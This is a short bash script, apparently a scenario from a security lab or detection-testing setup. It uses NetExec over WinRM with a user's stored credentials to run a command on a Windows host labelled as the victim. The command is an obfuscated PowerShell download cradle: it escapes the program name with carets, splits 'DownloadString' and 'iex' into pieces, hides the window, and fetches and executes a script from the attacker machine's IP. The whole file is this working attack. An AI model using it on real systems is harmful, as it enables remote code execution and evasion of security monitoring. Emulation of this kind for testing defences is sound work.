#!/usr/bin/env bash
set -uo pipefail
cd "$(dirname "$0")"
source ../lab.env 2>/dev/null || { echo "copy scenarios/lab.env.example to scenarios/lab.env"; exit 1; }
ME=$(hostname -I | awk '{print $1}')
nxc winrm "$VICTIM_WIN" -u jdoe -p "$JDOE_PASS" -x \
  "cmd.exe /c \"p^o^w^e^r^s^h^e^l^l -nop -w h -c \"\$a='Down'+'loadStr'+'ing';try{(New-Object Net.WebClient).\$a('http://$ME/a.ps1')|&('ie'+'x')}catch{}\"\""
